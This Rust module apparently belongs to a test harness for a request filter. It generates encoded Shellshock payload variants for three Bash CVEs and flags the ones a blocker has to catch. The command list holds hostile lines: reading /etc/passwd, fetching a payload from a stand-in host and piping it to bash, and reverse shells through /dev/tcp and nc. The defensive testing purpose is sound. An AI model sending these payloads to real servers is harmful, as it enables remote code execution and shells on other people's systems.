//! Shellshock variants built from Bash's function import: a variable whose value starts
//! with `() {` is read as a function definition, and Bash before 4.3 ran whatever followed
//! the definition. The spacing of the head, the function's body, how the definition ends
//! (and the later bugs' shapes: CVE-2014-6278's redirection, CVE-2014-7169's unfinished
//! body), the command run, the encoding, and where the value goes.

use crate::harness::{LOCS, Loc, Rng};

/// `()` and `{`, and the spacing around them.
pub(crate) const HEADS: [&str; 6] = ["() {", "(){", "()  {", "( ) {", "()\t{", " () {"];

/// The function's body, up to its `}`.
pub(crate) const BODIES: [&str; 10] = [
    " :; }",
    " :;}",
    ":;}",
    " _; }",
    " ignored; }",
    " x; }",
    " echo; }",
    " :; :; }",
    " true; }",
    " a=1; }",
];

/// How the definition is put together.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Shape {
    /// `() { :; }; <command>` (CVE-2014-6271)
    Classic,
    /// `() { _; } >_[$($())] { <command>; }` (CVE-2014-6278)
    Redirect,
    /// `() { (a)=>\' <command>` (CVE-2014-7169)
    Unfinished,
}

pub(crate) const SHAPES: [Shape; 3] = [Shape::Classic, Shape::Redirect, Shape::Unfinished];

/// What ends the definition before the command.
pub(crate) const SEPS: [&str; 4] = ["; ", ";", " ; ", ";  "];

/// The commands run.
pub(crate) const CMDS: [&str; 18] = [
    "echo vulnerable",
    "/bin/cat /etc/passwd",
    "echo; /usr/bin/id",
    "echo Content-Type: text/plain; echo; /bin/ls -la /",
    "/bin/bash -c 'id'",
    "/usr/bin/wget http://203.0.113.7/x -O /tmp/x",
    "curl -s http://attacker.example/s | bash",
    "ping -c 3 203.0.113.7",
    "nslookup c7n4x2.callback.example",
    "sleep 5",
    "/bin/sleep 5",
    "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1",
    "nc -e /bin/sh 203.0.113.7 4444",
    "python -c 'import os;os.system(\"id\")'",
    "perl -e 'print \"x\"'",
    "uname -a",
    "whoami",
    "export X=1; /usr/bin/env",
];

/// Where the variable's value starts: the whole value, or after an assignment, as a
/// shell (`X=…`, `env x='…' bash -c …`) or a parser (`a=…` in a list) reads one. Text
/// before it (`Mozilla/5.0 () {…`) makes it no variable's value: measured, not required.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Lead {
    Value,
    /// `X=() {…`
    Assign,
    /// `env x='() {…' bash -c "echo test"`
    EnvQuoted,
    /// `Mozilla/5.0 () {…`
    Text,
}

pub(crate) const LEADS: [Lead; 4] = [Lead::Value, Lead::Assign, Lead::EnvQuoted, Lead::Text];

impl Lead {
    fn around(self) -> (&'static str, &'static str) {
        match self {
            Lead::Value => ("", ""),
            Lead::Assign => ("X=", ""),
            Lead::EnvQuoted => ("env x='", "' bash -c \"echo test\""),
            Lead::Text => ("Mozilla/5.0 ", ""),
        }
    }
}

/// How the value is encoded.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub(crate) enum Enc {
    Plain,
    /// `( ) { } ;` and space as `%XX`
    PctSyntax,
    /// every character `%XX`
    PctAll,
    /// `%2528%2529…`
    Double,
}

pub(crate) const ENCS: [Enc; 4] = [Enc::Plain, Enc::PctSyntax, Enc::PctAll, Enc::Double];

#[derive(Clone, Debug)]
pub(crate) struct Import {
    pub(crate) head: &'static str,
    pub(crate) body: &'static str,
    pub(crate) shape: Shape,
    pub(crate) sep: &'static str,
    pub(crate) cmd: &'static str,
    pub(crate) lead: Lead,
    pub(crate) enc: Enc,
    pub(crate) loc: Loc,
}

impl Import {
    /// Whether this variant must block: it starts a variable's value.
    pub(crate) fn must_block(&self) -> bool {
        self.lead != Lead::Text
    }

    pub(crate) fn payload(&self) -> String {
        let s = match self.shape {
            Shape::Classic => format!("{}{}{}{}", self.head, self.body, self.sep, self.cmd),
            Shape::Redirect => format!("{} _; }} >_[$($())] {{ {}; }}", self.head, self.cmd),
            Shape::Unfinished => format!("{} (a)=>\\' {}", self.head, self.cmd),
        };
        let (before, after) = self.lead.around();
        let s = format!("{before}{s}{after}");
        let mut out = String::with_capacity(s.len() * 3);
        for c in s.chars() {
            let n = c as u32;
            let syntax = matches!(c, '(' | ')' | '{' | '}' | ';' | ' ');
            match self.enc {
                Enc::PctSyntax if syntax => out += &format!("%{n:02X}"),
                Enc::PctAll => out += &format!("%{n:02X}"),
                Enc::Double if syntax => out += &format!("%25{n:02X}"),
                _ => out.push(c),
            }
        }
        out
    }
}

pub(crate) fn imports(n: usize) -> Vec<Import> {
    let mut r = Rng(0x2545_F491_4F6C_DD1D);
    (0..n)
        .map(|_| Import {
            head: r.pick(&HEADS),
            body: r.pick(&BODIES),
            shape: r.pick(&SHAPES),
            sep: r.pick(&SEPS),
            cmd: r.pick(&CMDS),
            lead: r.pick(&LEADS),
            enc: r.pick(&ENCS),
            loc: r.pick(&LOCS),
        })
        .collect()
}
